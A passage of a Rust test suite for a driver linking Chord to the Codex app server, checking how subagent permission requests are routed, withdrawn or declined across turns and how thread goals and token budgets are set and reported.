        &out[..at_end],
        [Event::TaskFinished {
            task: "left".into(),
            call: Some("sp".into()),
            status: TaskStatus::Lost,
            summary: None,
            reports: false,
        }],
        "the one still out ends, with no word of how, before the turn does"
    );
}

#[test]
fn a_subagent_s_request_asks_under_the_call_that_started_it() {
    let mut driver = ready();
    turn(&mut driver, M1);
    events(
        &mut driver,
        &[spawn(
            "item/completed",
            "sp",
            json!({"child-1": {"status": "running"}}),
        )],
    );
    let reading = read(
        &mut driver,
        server_request(
            41,
            "item/commandExecution/requestApproval",
            json!({"threadId": "child-1", "turnId": "child-turn", "itemId": "c-child",
                   "command": "npm test -- export", "availableDecisions": ["accept", "decline"]}),
        ),
    );
    assert!(reading.writes.is_empty(), "it waits for the user");
    assert!(
        matches!(&reading.events[..], [Event::PermissionAsked { request, call: None, parent: Some(parent), .. }]
            if *request == key(&driver, "41") && parent == "sp"),
        "{:?}",
        reading.events
    );
    let line: Value = serde_json::from_str(
        &driver
            .answer(&key(&driver, "41"), Choice::Allow, None)
            .unwrap(),
    )
    .unwrap();
    assert_eq!(line["id"], 41);
    assert_eq!(line["result"]["decision"], "accept");

    // One left open when the session's turn ends is withdrawn with it.
    read(
        &mut driver,
        server_request(
            42,
            "item/commandExecution/requestApproval",
            json!({"threadId": "child-1", "turnId": "child-turn", "itemId": "c-child-2",
                   "command": "npm test", "availableDecisions": ["accept", "decline"]}),
        ),
    );
    let reading = read(&mut driver, completed("completed"));
    assert!(
        reading.events.iter().any(
            |event| matches!(event, Event::Withdrawn { request } if *request == key(&driver, "42"))
        ),
        "{:?}",
        reading.events
    );
    assert!(written(&reading.writes)
        .iter()
        .any(|line| line["id"] == 42 && line["result"]["decision"] == "decline"));
}

/// The session's thread starting a turn of Codex's own, with no message.
fn turn_started(id: &str) -> Value {
    notification(
        "turn/started",
        json!({"threadId": THREAD, "turn": {"id": id, "status": "inProgress", "items": []}}),
    )
}

/// A request for a command from a subagent's thread.
fn child_asks(id: i64, thread: &str, turn: Value) -> Value {
    server_request(
        id,
        "item/commandExecution/requestApproval",
        json!({"threadId": thread, "turnId": turn, "itemId": format!("c-{id}"),
               "command": "npm test", "availableDecisions": ["accept", "decline"]}),
    )
}

#[test]
fn a_subagent_of_a_turn_that_ended_is_refused_and_unheard_in_the_next() {
    let mut driver = ready();
    turn(&mut driver, M1);
    events(
        &mut driver,
        &[spawn(
            "item/completed",
            "sp",
            json!({"child-1": {"status": "running"}}),
        )],
    );
    events(&mut driver, &[completed("completed")]);

    // Between turns, and in a later one, it asks and is told no.
    let between = read(&mut driver, child_asks(90, "child-1", json!("old-turn")));
    assert!(between.events.is_empty(), "{:?}", between.events);
    assert!(written(&between.writes)
        .iter()
        .any(|line| line["id"] == 90 && line["result"]["decision"] == "decline"));
    read(&mut driver, turn_started("turn-2"));
    let late = read(&mut driver, child_asks(91, "child-1", json!("old-turn")));
    assert!(
        !late
            .events
            .iter()
            .any(|e| matches!(e, Event::PermissionAsked { .. })),
        "late child request leaked: {:?}",
        late.events
    );
    assert!(written(&late.writes)
        .iter()
        .any(|line| line["id"] == 91 && line["result"]["decision"] == "decline"));

    // Its thread's word is not this turn's either.
    let out = events(
        &mut driver,
        &[notification(
            "turn/completed",
            json!({"threadId": "child-1", "turn": {"id": "old-turn", "status": "failed", "items": [], "error": null}}),
        )],
    );
    assert!(out.is_empty(), "{out:?}");
}

/// A session whose subagent `child-1` finished in the turn before the one
/// that runs, which is turn 1.
fn child_of_an_earlier_turn() -> AppServer {
    let mut driver = ready();
    let mut spawned = spawn(
        "item/completed",
        "sp",
        json!({"child-1": {"status": "completed"}}),
    );
    spawned["params"]["turnId"] = json!("turn-0");
    events(
        &mut driver,
        &[
            turn_started("turn-0"),
            spawned,
            turn_note("turn/completed", "turn-0", "completed"),
            turn_started("turn-1"),
        ],
    );
    driver
}

#[test]
fn a_subagent_set_working_again_in_a_later_turn_asks_in_it() {
    for tool in ["sendInput", "sendMessage", "followupTask", "resumeAgent"] {
        let mut driver = child_of_an_earlier_turn();
        events(
            &mut driver,
            &[collab("again", tool, json!({"child-1": {}}))],
        );
        let reading = read(&mut driver, child_asks(93, "child-1", json!(null)));
        assert!(
            reading
                .events
                .iter()
                .any(|e| matches!(e, Event::PermissionAsked { .. })),
            "{tool}: {:?}",
            reading.events
        );
        assert!(reading.writes.is_empty(), "{tool}");
    }
    // Waiting on it or stopping it does not.
    for tool in ["wait", "closeAgent", "interruptAgent", "listAgents"] {
        let mut driver = child_of_an_earlier_turn();
        events(
            &mut driver,
            &[collab("again", tool, json!({"child-1": {}}))],
        );
        let reading = read(&mut driver, child_asks(94, "child-1", json!(null)));
        assert!(reading.events.is_empty(), "{tool}: {:?}", reading.events);
    }
}

/// The tasks a reading starts and ends, as (task, call, thread) for a
/// start and (task, call, status) for an end.
fn runs(out: &[Event]) -> Vec<String> {
    out.iter()
        .filter_map(|event| match event {
            Event::TaskStarted {
                task, call, thread, ..
            } => Some(format!(
                "start {task} {} {}",
                call.as_deref().unwrap_or("-"),
                thread.as_deref().unwrap_or("-")
            )),
            Event::TaskFinished {
                task, call, status, ..
            } => Some(format!(
                "end {task} {} {status:?}",
                call.as_deref().unwrap_or("-")
            )),
            _ => None,
        })
        .collect()
}

#[test]
fn a_subagent_set_working_again_runs_again_as_a_task_of_its_own() {
    let mut driver = ready();
    turn(&mut driver, M1);
    let out = events(
        &mut driver,
        &[
            child_started("child-1", "explorer"),
            spawn(
                "item/completed",
                "sp",
                json!({"child-1": {"status": "completed", "message": "Found it."}}),
            ),
        ],
    );
    assert_eq!(
        runs(&out),
        ["start child-1 sp child-1", "end child-1 sp Completed"]
    );

    // Written to, it is at work again: a run of its own under that call,
    // with what it was asked, as the same subagent.
    let mut message = collab(
        "msg",
        "sendInput",
        json!({"child-1": {"status": "running"}}),
    );
    message["params"]["item"]["prompt"] = json!("Now check the tests.");
    let out = events(&mut driver, &[message]);
    assert_eq!(runs(&out), ["start child-1#msg msg child-1"]);
    assert!(
        out.iter().any(|event| matches!(event, Event::TaskStarted { prompt: Some(prompt), role: Some(role), nickname: Some(_), .. }
            if prompt == "Now check the tests." && role == "explorer")),
        "{out:?}"
    );
    // Its requests come under that call while it runs.
    let asked = read(
        &mut driver,
        child_asks(95, "child-1", json!("child-turn-2")),
    );
    assert!(
        matches!(&asked.events[..], [Event::PermissionAsked { parent: Some(parent), .. }] if parent == "msg"),
        "{:?}",
        asked.events
    );
    // Its own turn ending ends that run, and its turn starting again
    // after a follow-up starts the next.
    let out = events(
        &mut driver,
        &[
            notification(
                "turn/completed",
                json!({"threadId": "child-1", "turn": {"id": "child-turn-2", "status": "completed", "items": [], "error": null}}),
            ),
            collab("more", "followupTask", json!({"child-1": {}})),
            notification(
                "turn/started",
                json!({"threadId": "child-1", "turn": {"id": "child-turn-3", "status": "inProgress", "items": []}}),
            ),
            collab("wa", "wait", json!({"child-1": {"status": "running"}})),
        ],
    );
    assert_eq!(
        runs(&out),
        [
            "end child-1#msg msg Completed",
            "start child-1#more more child-1"
        ]
    );
    let out = events(&mut driver, &[completed("completed")]);
    assert_eq!(runs(&out), ["end child-1#more more Lost"]);
}

#[test]
fn a_subagent_of_an_earlier_turn_runs_again_under_the_later_turn_s_call() {
    let mut driver = child_of_an_earlier_turn();
    // Its own thread starting a turn before this turn sets it working is
    // not this turn's.
    let out = events(
        &mut driver,
        &[notification(
            "turn/started",
            json!({"threadId": "child-1", "turn": {"id": "child-turn-0", "status": "inProgress", "items": []}}),
        )],
    );
    assert!(out.is_empty(), "{out:?}");
    let out = events(
        &mut driver,
        &[
            collab("again", "resumeAgent", json!({"child-1": {}})),
            notification(
                "turn/started",
                json!({"threadId": "child-1", "turn": {"id": "child-turn-2", "status": "inProgress", "items": []}}),
            ),
            collab(
                "wa",
                "wait",
                json!({"child-1": {"status": "errored", "message": "no network"}}),
            ),
        ],
    );
    assert_eq!(
        runs(&out),
        [
            "start child-1#again again child-1",
            "end child-1#again again Failed"
        ]
    );

    // A call of a later turn that finds it at work with no call of that
    // turn's having set it working takes its run.
    events(&mut driver, &[completed("completed")]);
    read(&mut driver, turn_started("turn-3"));
    let mut waited = collab("wa3", "wait", json!({"child-1": {"status": "running"}}));
    waited["params"]["turnId"] = json!("turn-3");
    let out = events(&mut driver, &[waited]);
    assert_eq!(runs(&out), ["start child-1#wa3 wa3 child-1"]);
}

#[test]
fn a_subagent_s_thread_crosses_the_wire_only_where_it_has_one() {
    let mut driver = ready();
    turn(&mut driver, M1);
    let out = events(
        &mut driver,
        &[spawn(
            "item/completed",
            "sp",
            json!({"child-1": {"status": "running"}}),
        )],
    );
    let started = out
        .iter()
        .find(|event| matches!(event, Event::TaskStarted { .. }))
        .expect("a task");
    assert_eq!(serde_json::to_value(started).unwrap()["thread"], "child-1");
    let mut other = started.clone();
    if let Event::TaskStarted { thread, .. } = &mut other {
        *thread = None;
    }
    assert!(serde_json::to_value(&other)
        .unwrap()
        .get("thread")
        .is_none());
}

/// A question from the chord server of a subagent's thread, with no turn
/// of its named.
fn child_elicits(id: i64, thread: &str) -> Value {
    server_request(
        id,
        "mcpServer/elicitation/request",
        json!({"threadId": thread, "turnId": null, "serverName": "chord", "message": "Start another?",
               "_meta": {"codex_approval_kind": "mcp_tool_call", "tool_name": "start", "tool_params": {}}}),
    )
}

/// Whether a reading withdraws a request, and answers the agent for it.
fn withdraws(driver: &AppServer, reading: &Reading, id: i64) -> bool {
    reading.events.iter().any(
        |e| matches!(e, Event::Withdrawn { request } if *request == key(driver, &id.to_string())),
    ) && written(&reading.writes)
        .iter()
        .any(|line| line["id"] == id && line.get("result").is_some())
}

#[test]
fn a_subagent_s_end_withdraws_what_it_asked_however_it_ends() {
    let ending: [(&str, Value); 4] = [
        (
            "its turn, with no turn of the request's",
            notification(
                "turn/completed",
                json!({"threadId": "child-1", "turn": {"id": "child-turn", "status": "interrupted", "items": [], "error": null}}),
            ),
        ),
        (
            "a wait",
            collab(
                "wa",
                "wait",
                json!({"child-1": {"status": "errored", "message": "no network"}}),
            ),
        ),
        (
            "a close",
            collab(
                "cl",
                "closeAgent",
                json!({"child-1": {"status": "shutdown"}}),
            ),
        ),
        (
            "an interrupt",
            collab(
                "in",
                "interruptAgent",
                json!({"child-1": {"status": "interrupted"}}),
            ),
        ),
    ];
    for (how, end) in ending {
        let mut driver = ready();
        turn(&mut driver, M1);
        events(
            &mut driver,
            &[spawn(
                "item/completed",
                "sp",
                json!({"child-1": {"status": "running"}, "child-2": {"status": "running"}}),
            )],
        );
        let asked = read(&mut driver, child_elicits(92, "child-1"));
        assert!(
            asked
                .events
                .iter()
                .any(|e| matches!(e, Event::PermissionAsked { .. })),
            "{how}"
        );
        read(&mut driver, child_elicits(96, "child-2"));
        let reading = read(&mut driver, end);
        assert!(
            withdraws(&driver, &reading, 92),
            "{how}: {:?}",
            reading.events
        );
        assert!(
            !withdraws(&driver, &reading, 96),
            "{how}: the other's stays"
        );
        let withdrawn = reading
            .events
            .iter()
            .position(|e| matches!(e, Event::Withdrawn { .. }));
        let finished = reading
            .events
            .iter()
            .position(|e| matches!(e, Event::TaskFinished { .. }));
        assert!(withdrawn < finished, "{how}: {:?}", reading.events);
    }
}

#[test]
fn two_runs_under_one_call_are_told_apart() {
    let mut driver = ready();
    turn(&mut driver, M1);
    let child_turn = |method: &str, id: &str| {
        notification(
            method,
            json!({"threadId": "child-1", "turn": {"id": id, "status": "completed", "items": [], "error": null}}),
        )
    };
    let out = events(
        &mut driver,
        &[
            spawn(
                "item/completed",
                "sp",
                json!({"child-1": {"status": "completed"}}),
            ),
            collab("msg", "sendMessage", json!({"child-1": {}})),
            child_turn("turn/started", "c2"),
            child_turn("turn/completed", "c2"),
            child_turn("turn/started", "c3"),
        ],
    );
    assert_eq!(
        runs(&out),
        [
            "start child-1 sp child-1",
            "end child-1 sp Completed",
            "start child-1#msg msg child-1",
            "end child-1#msg msg Completed",
            "start child-1#msg#3 msg child-1"
        ]
    );
}

#[test]
fn each_call_codex_makes_on_its_subagents_is_a_subagents_step_with_its_act() {
    let acts = [
        ("wait", "wait"),
        ("sendInput", "message"),
        ("sendMessage", "message"),
        ("followupTask", "followup"),
        ("interruptAgent", "interrupt"),
        ("closeAgent", "stop"),
        ("resumeAgent", "resume"),
        ("listAgents", "list"),
    ];
    for (tool, act) in acts {
        let item = json!({"type": "collabAgentToolCall", "id": "c", "tool": tool, "status": "completed",
                          "senderThreadId": THREAD, "receiverThreadIds": ["a", "b"], "prompt": "Go on.",
                          "model": null, "reasoningEffort": null, "agentsStates": {}});
        let (name, kind, input) = call_of(&item).expect(tool);
        assert_eq!((name.as_str(), kind), (tool, ToolKind::Subagents));
        assert_eq!(
            input,
            json!({"act": act, "subagents": ["a", "b"], "prompt": "Go on."}),
            "{tool}"
        );
    }
    // One Codex adds later is a step of its own, with what it asked.
    let item = json!({"type": "collabAgentToolCall", "id": "c", "tool": "teleportAgent",
                      "receiverThreadIds": ["a"], "prompt": "Hop."});
    assert_eq!(
        call_of(&item),
        Some((
            "teleportAgent".to_string(),
            ToolKind::Other,
            json!({"prompt": "Hop."})
        ))
    );
}

/// A driver that resumed the conversation `THREAD` through `thread/resume`,
/// with none of its earlier turns played through it.
fn resumed() -> AppServer {
    let mut driver = launch_with(&HashMap::new(), |launch| {
        launch.resume = true;
        launch.session = Some(THREAD);
    });
    let (lines, _) = handshake(
        &mut driver,
        json!({"account": {"type": "chatgpt", "email": null, "planType": "plus"},
               "requiresOpenaiAuth": true}),
    );
    assert!(lines.iter().any(|line| line["method"] == "thread/resume"));
    driver
}

#[test]
fn a_resumed_session_takes_up_a_subagent_of_its_conversation_set_working() {
    for (tool, states) in [
        ("resumeAgent", json!({"old-child": {"status": "running"}})),
        ("sendInput", json!({"old-child": {}})),
        ("followupTask", json!({"old-child": {}})),
        ("wait", json!({"old-child": {"status": "running"}})),
    ] {
        let mut driver = resumed();
        turn(&mut driver, M1);
        let mut out = events(&mut driver, &[collab("again", tool, states)]);
        out.extend(events(
            &mut driver,
            &[notification(
                "turn/started",
                json!({"threadId": "old-child", "turn": {"id": "oc-2", "status": "inProgress", "items": []}}),
            )],
        ));
        assert_eq!(
            runs(&out),
            ["start old-child#again again old-child"],
            "{tool}"
        );
        let asked = read(&mut driver, child_asks(201, "old-child", json!("oc-2")));
        assert!(asked.writes.is_empty(), "{tool}: {:?}", asked.writes);
        assert!(
            matches!(&asked.events[..], [Event::PermissionAsked { parent: Some(parent), .. }] if parent == "again"),
            "{tool}: {:?}",
            asked.events
        );
    }
    // A thread no call of its names is still none of its own.
    let mut driver = resumed();
    turn(&mut driver, M1);
    let reading = read(&mut driver, child_asks(202, "stranger", json!(null)));
    assert!(reading.events.is_empty());
}

#[test]
fn a_subagent_whose_run_ended_asks_only_once_set_working_again() {
    let ended_by: [(&str, Value); 3] = [
        (
            "a close",
            collab(
                "close",
                "closeAgent",
                json!({"child-1": {"status": "shutdown"}}),
            ),
        ),
        (
            "a wait",
            collab(
                "wa",
                "wait",
                json!({"child-1": {"status": "completed", "message": "Done."}}),
            ),
        ),
        (
            "its turn",
            notification(
                "turn/completed",
                json!({"threadId": "child-1", "turn": {"id": "ct", "status": "completed", "items": [], "error": null}}),
            ),
        ),
    ];
    for (how, end) in ended_by {
        let mut driver = ready();
        turn(&mut driver, M1);
        events(
            &mut driver,
            &[
                spawn(
                    "item/completed",
                    "sp",
                    json!({"child-1": {"status": "running"}}),
                ),
                end,
            ],
        );
        let late = read(&mut driver, child_elicits(203, "child-1"));
        assert!(late.events.is_empty(), "{how}: {:?}", late.events);
        assert!(
            written(&late.writes)
                .iter()
                .any(|line| line["id"] == 203 && line.get("result").is_some()),
            "{how}: declined"
        );

        // Given more to do, it may ask under that call.
        let mut again = collab("more", "followupTask", json!({"child-1": {}}));
        again["method"] = json!("item/started");
        again["params"]["item"]["status"] = json!("inProgress");
        events(&mut driver, &[again]);
        let asked = read(&mut driver, child_elicits(204, "child-1"));
        assert!(
            matches!(&asked.events[..], [Event::PermissionAsked { parent: Some(parent), .. }] if parent == "more"),
            "{how}: {:?}",
            asked.events
        );
    }
    // Its own thread starting a turn again is new work too.
    let mut driver = ready();
    turn(&mut driver, M1);
    events(
        &mut driver,
        &[
            spawn(
                "item/completed",
                "sp",
                json!({"child-1": {"status": "running"}}),
            ),
            collab(
                "close",
                "closeAgent",
                json!({"child-1": {"status": "shutdown"}}),
            ),
            notification(
                "turn/started",
                json!({"threadId": "child-1", "turn": {"id": "ct2", "status": "inProgress", "items": []}}),
            ),
        ],
    );
    let asked = read(&mut driver, child_elicits(205, "child-1"));
    assert!(
        matches!(&asked.events[..], [Event::PermissionAsked { .. }]),
        "{:?}",
        asked.events
    );
}

#[test]
fn a_follow_up_done_by_the_time_its_call_returns_is_a_run_that_ended() {
    let start = |tool: &str| {
        let mut began = collab("msg", tool, json!({"child-1": {}}));
        began["method"] = json!("item/started");
        began["params"]["item"]["status"] = json!("inProgress");
        began
    };
    let mut driver = ready();
    turn(&mut driver, M1);
    events(
        &mut driver,
        &[spawn(
            "item/completed",
            "sp",
            json!({"child-1": {"status": "completed"}}),
        )],
    );
    let out = events(
        &mut driver,
        &[
            start("sendInput"),
            collab(
                "msg",
                "sendInput",
                json!({"child-1": {"status": "completed", "message": "Quick answer"}}),
            ),
        ],
    );
    assert_eq!(
        runs(&out),
        [
            "start child-1#msg msg child-1",
            "end child-1#msg msg Completed"
        ]
    );
    assert!(out
        .iter()
        .any(|e| matches!(e, Event::TaskFinished { summary: Some(s), .. } if s == "Quick answer")));
    // Told again, the call's run has ended already.
    let out = events(
        &mut driver,
        &[collab(
            "wa",
            "wait",
            json!({"child-1": {"status": "completed"}}),
        )],
    );
    assert!(runs(&out).is_empty(), "{out:?}");

    // A call that failed gave it nothing to do, whatever state it gives.
    let mut driver = ready();
    turn(&mut driver, M1);
    events(
        &mut driver,
        &[spawn(
            "item/completed",
            "sp",
            json!({"child-1": {"status": "completed"}}),
        )],
    );
    let mut failed = collab(
        "msg",
        "followupTask",
        json!({"child-1": {"status": "completed", "message": "Earlier answer"}}),
    );
    failed["params"]["item"]["status"] = json!("failed");
    let out = events(&mut driver, &[start("followupTask"), failed]);
    assert!(runs(&out).is_empty(), "{out:?}");
    let late = read(&mut driver, child_elicits(206, "child-1"));
    assert!(late.events.is_empty(), "{:?}", late.events);
}

#[test]
fn work_given_to_a_busy_subagent_is_its_next_run_under_the_call_that_gave_it() {
    let mut driver = ready();
    turn(&mut driver, M1);
    events(
        &mut driver,
        &[spawn(
            "item/completed",
            "sp",
            json!({"child-1": {"status": "running"}}),
        )],
    );
    let mut queued = collab(
        "msg",
        "sendMessage",
        json!({"child-1": {"status": "running"}}),
    );
    queued["params"]["item"]["prompt"] = json!("After the scan, check the tests.");
    assert!(runs(&events(&mut driver, &[queued])).is_empty());
    let child_turn = |method: &str, id: &str, status: &str| {
        notification(
            method,
            json!({"threadId": "child-1",
                   "turn": {"id": id, "status": status, "items": [], "error": null}}),
        )
    };
    // Its scan ends under the call that started it.
    let out = events(
        &mut driver,
        &[child_turn("turn/completed", "child-turn-1", "completed")],
    );
    assert_eq!(runs(&out), ["end child-1 sp Completed"]);
    // The work it was given is yet to be taken up, so it may still ask.
    let asked = read(&mut driver, child_elicits(207, "child-1"));
    assert!(
        asked
            .events
            .iter()
            .any(|e| matches!(e, Event::PermissionAsked { .. })),
        "{:?}",
        asked.events
    );
    let out = events(
        &mut driver,
        &[child_turn("turn/started", "child-turn-2", "inProgress")],
    );
    assert_eq!(runs(&out), ["start child-1#msg msg child-1"]);
    assert!(out.iter().any(|e| matches!(e,
        Event::TaskStarted { prompt: Some(p), .. } if p == "After the scan, check the tests.")));
    let out = events(
        &mut driver,
        &[child_turn("turn/completed", "child-turn-2", "completed")],
    );
    assert_eq!(runs(&out), ["end child-1#msg msg Completed"]);
    // Nothing more was given, so a later state starts no run.
    let out = events(
        &mut driver,
        &[collab(
            "wa",
            "wait",
            json!({"child-1": {"status": "completed"}}),
        )],
    );
    assert!(runs(&out).is_empty(), "{out:?}");
}

/// A thread's goal as Codex answers and tells it, standing as `status`.
fn codex_goal(status: &str) -> Value {
    json!({"threadId": THREAD, "objective": "ship", "status": status, "tokenBudget": 5000,
           "tokensUsed": 1200, "timeUsedSeconds": 30, "createdAt": 1000, "updatedAt": 1030})
}

fn heard_as(status: GoalStatus, paused: bool) -> Heard {
    Heard {
        objective: "ship".into(),
        status,
        paused,
        budget: Some(5000),
        tokens_used: 1200,
        seconds_used: 30,
        set_at: 1000,
        updated_at: 1030,
    }
}

/// Asks the driver about the goal, and hands back the line it wrote and
/// the key its answer comes under.
/// The goal answers in `replies`, each checked for its number among the
/// goal reports, which is then left out.
fn goal_answers(
    replies: Vec<(String, Result<Value, String>)>,
) -> Vec<(String, Result<Value, String>)> {
    replies
        .into_iter()
        .map(|(key, reply)| {
            let reply = reply.map(|reply| {
                assert!(
                    reply["order"].as_u64().is_some_and(|order| order > 0),
                    "{reply}"
                );
                reply["goal"].clone()
            });
            (key, reply)
        })
        .collect()
}

/// `told` with each goal report's number left out, once checked to rise.
fn unordered(told: Vec<Event>) -> Vec<Event> {
    let mut last = 0;
    told.into_iter()
        .map(|event| match event {
            Event::GoalReport {
                conversation,
                goal,
                order,
            } => {
                assert!(order > last, "{order} after {last}");
                last = order;
                Event::GoalReport {
                    conversation,
                    goal,
                    order: 0,
                }
            }
            other => other,
        })
        .collect()
}

fn goal_request(driver: &mut AppServer, ask: Ask, goal: &Goal) -> (Value, String) {
    let control = Control::Goal {
        ask,
        goal: Box::new(goal.clone()),
    };
    match driver.control(&control).unwrap() {
        Sending::Request { line, key } => (serde_json::from_str(&line).unwrap(), key),
        other => panic!("{other:?}"),
    }
}

#[test]
fn codex_s_goal_reads_in_chord_s_words() {
    for (status, chord, paused) in [
        ("active", GoalStatus::Active, false),
        ("paused", GoalStatus::Active, true),
        ("blocked", GoalStatus::Stuck, false),
        ("usageLimited", GoalStatus::WaitsForLimit, false),
        ("budgetLimited", GoalStatus::BudgetSpent, false),
        ("complete", GoalStatus::Met, false),
        (
            "waitsForReview",
            GoalStatus::Other("waitsForReview".into()),
            false,
        ),
    ] {
        assert_eq!(
            heard_goal(&codex_goal(status)),
            Some(heard_as(chord, paused)),
            "{status}"
        );
    }
    let unbudgeted = json!({"objective": "ship", "status": "active", "tokenBudget": null});
    assert_eq!(heard_goal(&unbudgeted).unwrap().budget, None);
    assert_eq!(heard_goal(&Value::Null), None);
    assert_eq!(
        heard_goal(&json!({"objective": " ", "status": "active"})),
        None
    );
}

#[test]
fn a_goal_request_goes_to_the_thread_as_codex_spells_it() {
    let mut driver = ready();
    let goal = Goal::new("ship", Some(5000), GoalEngine::Native, 0).unwrap();
    let answer = |status: &str| serde_json::to_value(heard_goal(&codex_goal(status))).unwrap();

    // A set clears what Codex has, then sets Chord's goal in its place.
    let (clear, key) = goal_request(&mut driver, Ask::Set, &goal);
    assert_eq!(clear["method"], "thread/goal/clear");
    assert_eq!(
        clear["params"],
        json!({"threadId": THREAD, "origin": "user"})
    );
    let reading = read(
        &mut driver,
        json!({"id": clear["id"], "result": {"cleared": true}}),
    );
    assert!(reading.replies.is_empty());
    let set = written(&reading.writes);
    assert_eq!(set.len(), 1);
    assert_eq!(set[0]["method"], "thread/goal/set");
    assert_eq!(
        set[0]["params"],
        json!({"threadId": THREAD, "objective": "ship", "status": "active",
               "tokenBudget": 5000, "origin": "user"})
    );
    let reading = read(
        &mut driver,
        json!({"id": set[0]["id"], "result": {"goal": codex_goal("active")}}),
    );
    assert_eq!(goal_answers(reading.replies), [(key, Ok(answer("active")))]);

    // Pause and Resume set Codex's standing alone.
    let paused = Goal {
        paused: true,
        ..goal.clone()
    };
    for (ask, goal, status) in [
        (Ask::Pause, &paused, "paused"),
        (Ask::Resume, &goal, "active"),
    ] {
        let (line, key) = goal_request(&mut driver, ask, goal);
        assert_eq!(line["method"], "thread/goal/set");
        assert_eq!(
            line["params"],
            json!({"threadId": THREAD, "status": status, "origin": "user"})
        );
        let reading = read(
            &mut driver,
            json!({"id": line["id"], "result": {"goal": codex_goal(status)}}),
        );
        assert_eq!(goal_answers(reading.replies), [(key, Ok(answer(status)))]);
    }

    // A goal Chord stopped, or met, keeps Codex from going on with it.
    let stopped = Goal {
        status: GoalStatus::Stopped,
        ..goal.clone()
    };
    let (line, _) = goal_request(&mut driver, Ask::Resume, &stopped);
    assert_eq!(line["params"]["status"], "paused");
    let met = Goal {
        status: GoalStatus::Met,
        ..goal.clone()
    };
    let (line, _) = goal_request(&mut driver, Ask::Resume, &met);
    assert_eq!(line["params"]["status"], "complete");

    let (clear, key) = goal_request(&mut driver, Ask::Clear, &goal);
    assert_eq!(clear["method"], "thread/goal/clear");
    let reading = read(
        &mut driver,
        json!({"id": clear["id"], "result": {"cleared": true}}),
    );
    assert!(reading.writes.is_empty());
    assert_eq!(goal_answers(reading.replies), [(key, Ok(Value::Null))]);
}

#[test]
fn a_goal_request_codex_refuses_is_refused_and_none_goes_before_ready() {
    let goal = Goal::new("ship", None, GoalEngine::Native, 0).unwrap();
    let control = Control::Goal {
        ask: Ask::Set,
        goal: Box::new(goal.clone()),
    };
    assert_eq!(
        fresh().control(&control).unwrap_err(),
        "Codex is not ready yet"
    );
    let mut driver = ready();
    let refused = json!({"code": -32600, "message": "goals are off"});
    // The clear before a set is refused: nothing is set.
    let (clear, key) = goal_request(&mut driver, Ask::Set, &goal);
    let reading = read(&mut driver, json!({"id": clear["id"], "error": refused}));
    assert!(reading.writes.is_empty());
    assert_eq!(reading.replies, [(key, Err("goals are off".into()))]);
    // The set itself is refused once Codex cleared the thread's goal: the
    // thread is left with none, which the core is told may be so.
    let (clear, key) = goal_request(&mut driver, Ask::Set, &goal);
    let reading = read(
        &mut driver,
        json!({"id": clear["id"], "result": {"cleared": false}}),
    );
    let set = written(&reading.writes);
    let reading = read(&mut driver, json!({"id": set[0]["id"], "error": refused}));
    assert_eq!(
        reading.replies,
        [(key, Ok(json!({"unsettled": "goals are off"})))]
    );
    // A pause refused is refused with nothing changed.
    let (line, key) = goal_request(&mut driver, Ask::Pause, &goal);
    let reading = read(&mut driver, json!({"id": line["id"], "error": refused}));
    assert_eq!(reading.replies, [(key, Err("goals are off".into()))]);
    // A set answered with a goal it cannot read was taken all the same.
    let (clear, key) = goal_request(&mut driver, Ask::Set, &goal);
    let reading = read(
        &mut driver,
        json!({"id": clear["id"], "result": {"cleared": false}}),
    );
    let set = written(&reading.writes);
    let reading = read(
        &mut driver,
        json!({"id": set[0]["id"], "result": {"goal": {"status": "active"}}}),
    );
    let unsettled = || Ok(json!({"unsettled": "Codex answered with no goal it names"}));
    assert_eq!(reading.replies, [(key, unsettled())]);
    // So is one whose goal is missing, null or not a goal at all, and a
    // pause or resume answered so.
    for answer in [json!({}), json!({"goal": null}), json!({"goal": "ship"})] {
        let (clear, key) = goal_request(&mut driver, Ask::Set, &goal);
        let reading = read(
            &mut driver,
            json!({"id": clear["id"], "result": {"cleared": true}}),
        );
        let set = written(&reading.writes);
        let reading = read(&mut driver, json!({"id": set[0]["id"], "result": answer}));
        assert_eq!(reading.replies, [(key, unsettled())], "{answer}");
        for ask in [Ask::Pause, Ask::Resume] {
            let (line, key) = goal_request(&mut driver, ask, &goal);
            let reading = read(&mut driver, json!({"id": line["id"], "result": answer}));
            assert_eq!(reading.replies, [(key, unsettled())], "{ask:?} {answer}");
        }
    }
}

#[test]
fn codex_tells_its_goal_as_it_changes_and_never_another_thread_s() {
    let mut driver = ready();
    assert_eq!(
        unordered(events(
            &mut driver,
            &[
                notification(
                    "thread/goal/updated",
                    json!({"threadId": THREAD, "turnId": "turn-1", "goal": codex_goal("blocked")})
                ),
                notification("thread/goal/cleared", json!({"threadId": THREAD})),
                notification(
                    "thread/goal/updated",
                    json!({"threadId": "sub-agent", "turnId": null, "goal": codex_goal("active")})
                ),
                notification("thread/goal/cleared", json!({"threadId": "sub-agent"})),
            ]
        )),
        [
            Event::GoalReport {
                conversation: THREAD.into(),
                goal: Some(heard_as(GoalStatus::Stuck, false)),
                order: 0,
            },
            Event::GoalReport {
                conversation: THREAD.into(),
                goal: None,
                order: 0,
            },
        ]
    );
}

#[test]
fn a_resumed_thread_s_goal_is_read_and_a_fresh_one_s_is_not() {
    let account = || {
        json!({"account": {"type": "chatgpt", "email": null, "planType": "plus"},
               "requiresOpenaiAuth": true})
    };
    let (lines, _) = handshake(&mut fresh(), account());
    assert!(lines.iter().all(|line| line["method"] != "thread/goal/get"));

    let vars = HashMap::new();
    for (answer, told) in [
        (
            json!({"result": {"goal": codex_goal("paused")}}),
            vec![Event::GoalReport {
                conversation: THREAD.into(),
                goal: Some(heard_as(GoalStatus::Active, true)),
                order: 0,
            }],
        ),
        (
            json!({"result": {"goal": null}}),
            vec![Event::GoalReport {
                conversation: THREAD.into(),
                goal: None,
                order: 0,
            }],
        ),
        // A Codex with no goals tells nothing.
        (
            json!({"error": {"code": -32601, "message": "unknown method"}}),
            vec![],
        ),
    ] {
        let mut driver = launch_with(&vars, |launch| {
            launch.session = Some(THREAD);
            launch.resume = true;
        });
        let (lines, _) = handshake(&mut driver, account());
        let read_goal = lines
            .iter()
            .find(|line| line["method"] == "thread/goal/get")
            .unwrap();
        assert_eq!(read_goal["params"], json!({"threadId": THREAD}));
        let mut answer = answer;
        answer["id"] = read_goal["id"].clone();
        assert_eq!(unordered(read(&mut driver, answer).events), told);
    }
}

#[test]
fn a_goal_put_back_is_set_with_what_is_left_of_its_budget() {
    let mut driver = ready();
    let goal = Goal {
        tokens_used: 900,
        ..Goal::new("ship", Some(1000), GoalEngine::Native, 0).unwrap()
    };
